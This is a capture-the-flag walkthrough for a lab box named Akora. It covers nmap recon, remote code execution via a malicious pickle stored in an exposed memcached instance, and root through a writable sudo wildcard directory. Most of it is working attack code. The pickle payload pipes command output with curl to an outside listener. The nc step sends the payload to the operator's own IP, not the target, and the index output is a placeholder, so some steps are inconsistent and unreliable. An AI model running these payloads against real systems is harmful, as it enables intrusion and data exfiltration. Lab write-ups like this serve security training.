![cover](images/akora/cover.jpg)

## Overview

Akora is a Flask app on 1337 with only two routes, / and /api/now, and a memcached instance exposed on 11211. The app reads a per-IP note from memcached with python-memcached, and values stored with flags=1 get unpickled on read. That is the whole RCE. Both flags.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.x.x
PORT     STATE SERVICE
1337/tcp open  unknown    # Flask/Werkzeug 3.1.9
11211/tcp open memcache
$ curl -s http://target:1337/
SOMETHING
$ curl -s http://target:1337/api/now
```

The index renders the per-IP memcached note as a bytes repr, /api/now is the app's clock and a decoy, there are no other routes, no cookies, identity is remote_addr only, and no SSTI (autoescape is on).

## Foothold: pickle via memcached flags

The note key per IP is flask_cache_<ip>, written on first visit. The memcached set flags field is client controlled, so a raw pickle with an os.system payload stored with flags=1 executes on the next page render:

```bash
$ python3 -c "
import pickle, os
class RCE:
    def __reduce__(self):
        return (os.system, ('id | curl -s -X POST --data-binary @- http://10.10.0.186:8899/x',))
open('p.bin','wb').write(pickle.dumps(RCE()))
"
$ (printf 'set flask_cache_10.10.0.186 1 0 %d\r\n' "$(wc -c < p.bin)"; cat p.bin; printf '\r\n') | nc 10.10.0.186 11211
$ curl -s http://target:1337/
uid=1000(akora)
$ cat /home/akora/user.txt
nestcon{akora_user_6e97ec8c5028}
```

Details: flags=0 renders raw text, flags=1 unpickles, flags=2 coerces to int and 500s. The box reaches the operator IP directly, so exfil over HTTP to a local listener works.

## Privilege escalation: the sudo wildcard

sudo -l shows (root) NOPASSWD: /usr/bin/python3 /opt/akora/*.py, and /opt/akora is owned by the akora user. Writing a script there and running it through the sudo rule is direct:

```bash
$ echo "import os; os.system('cat /root/root.txt > /tmp/rf; chmod 644 /tmp/rf')" > /opt/akora/x.py
$ sudo python3 /opt/akora/x.py
$ cat /tmp/rf
nestcon{akora_root_8bbd327895e1}
```
